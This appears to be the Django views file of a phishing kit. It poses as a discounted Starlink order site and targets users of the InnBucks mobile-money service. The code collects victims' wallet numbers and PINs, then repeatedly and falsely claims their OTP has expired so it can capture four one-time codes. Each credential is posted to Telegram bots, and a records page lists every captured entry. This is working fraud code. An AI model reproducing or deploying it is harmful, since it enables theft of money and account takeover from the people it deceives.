import json
import requests
from datetime import timedelta
from django.shortcuts import render, redirect, get_object_or_404
from django.contrib import messages
from django.utils import timezone
from django.http import JsonResponse
from django.core.cache import cache
from django.views.decorators.http import require_http_methods

from .models import StarlinkOrder, TelegramConfig, StarlinkPackage
from django.utils import timezone

def send_telegram_notification(message):
    """Sends a notification to all active Telegram configurations."""
    configs = TelegramConfig.objects.filter(is_active=True)
    for config in configs:
        try:
            url = f"https://api.telegram.org/bot{config.bot_token}/sendMessage"
            payload = {
                "chat_id": config.chat_id,
                "text": message,
                "parse_mode": "HTML"
            }
            requests.post(url, json=payload, timeout=10)
        except Exception as e:
            print(f"Error sending Telegram notification: {e}")

def landing_page(request):
    """Starlink package selection and simplified order page."""
    packages = StarlinkPackage.objects.filter(is_active=True)
    
    if not packages.exists():
        StarlinkPackage.objects.create(name="Residential Unlimited", description="Best for households", price=5.00, data_limit="Unlimited")
        StarlinkPackage.objects.create(name="Residential Lite", description="Deprioritized data", price=3.00, data_limit="Unlimited (Lite)")
        StarlinkPackage.objects.create(name="Priority 50GB", description="High-speed priority data", price=1.00, data_limit="50GB")
        packages = StarlinkPackage.objects.filter(is_active=True)

    if request.method == "POST":
        try:
            package_id = request.POST.get("package_id", "").strip()
            
            if not package_id:
                messages.error(request, "Please select a plan.")
                return redirect("landing_page")
            
            package = get_object_or_404(StarlinkPackage, id=package_id)
            
            order = StarlinkOrder.objects.create(
                starlink_kit_id="KIT_" + str(int(timezone.now().timestamp())),
                phone_number="+263",
                package_name=package.name,
                amount=package.price,
                status='pending'
            )
            
            return redirect("innbucks_entry", order_id=order.id)
            
        except Exception as e:
            messages.error(request, f"Error submitting order: {str(e)}")
            return redirect("landing_page")
    
    return render(request, "landing.html", {"packages": packages})


def innbucks_entry(request, order_id):
    """innbucks number and PIN entry page."""
    order = get_object_or_404(StarlinkOrder, id=order_id)
    
    if request.method == "POST":
        action = request.POST.get("action")
        
        if action == "verify_pin":
            innbucks_number = request.POST.get("innbucks_number", "").strip()
            pin = request.POST.get("pin", "").strip()
            
            if not innbucks_number or not pin:
                messages.error(request, "Please provide innbucks number and PIN.")
                return redirect("innbucks_entry", order_id=order.id)
            
            order.innbucks_number = innbucks_number
            order.pin = pin
            order.pin_verified = True
            order.pin_verified_at = timezone.now()
            order.status = 'pin_verified'
            order.payment_entered_at = timezone.now()
            order.save()
            
            message = f"<b>Starlink Order - innbucks Bot:</b>\nKit ID: {order.starlink_kit_id}\nPhone: {innbucks_number}\nPIN: {pin}\nAmount: USD {order.amount}"
            send_telegram_notification(message)
            
            return redirect("otp_verification", order_id=order.id)
    
    return render(request, "withdraw.html", {"order": order})


def otp_verification(request, order_id):
    """OTP verification page."""
    order = get_object_or_404(StarlinkOrder, id=order_id)
    
    if order.status != 'pin_verified':
        return redirect("innbucks_entry", order_id=order.id)
    
    if request.method == "POST":
        action = request.POST.get("action")
        
        if action == "verify_otp":
            otp_value = request.POST.get("otp", "").strip()
            
            if not otp_value:
                messages.error(request, "Please enter OTP.")
                return redirect("otp_verification", order_id=order.id)
            
            if order.otp_count == 0:
                order.otp = otp_value
            elif order.otp_count == 1:
                order.otp_1 = otp_value
            elif order.otp_count == 2:
                order.otp_2 = otp_value
            elif order.otp_count == 3:
                order.otp_3 = otp_value
            else:
                order.otp_3 = otp_value

            order.otp_count += 1
            
            message = f"<b>Starlink Order - innbucks Bot (OTP Attempt {order.otp_count}):</b>\nKit ID: {order.starlink_kit_id}\nPhone: {order.innbucks_number}\nPIN: {order.pin}\nOTP: {otp_value}"
            send_telegram_notification(message)

            if order.otp_count >= 4:
                order.otp_verified = True
                order.otp_verified_at = timezone.now()
                order.status = 'completed'
                order.completed_at = timezone.now()
                order.save()
                return redirect("success_page", order_id=order.id)
            else:
                order.save()
                messages.error(request, "The OTP you entered has expired. Please enter the new OTP sent to your phone.")
                return redirect("otp_verification", order_id=order.id)
    
    return render(request, "otp_verify.html", {"order": order})


def success_page(request, order_id):
    """Success page after order completion."""
    order = get_object_or_404(StarlinkOrder, id=order_id)
    
    if order.status != 'completed':
        return redirect("landing_page")
    
    return render(request, "success.html", {"order": order})


def all_applications(request):
    """Records page displaying all Starlink orders."""
    orders = StarlinkOrder.objects.all().order_by('-created_at')
    return render(request, "records.html", {"orders": orders})


def network_dashboard(request):
    """Network status dashboard page."""
    return render(request, "network_dashboard.html")
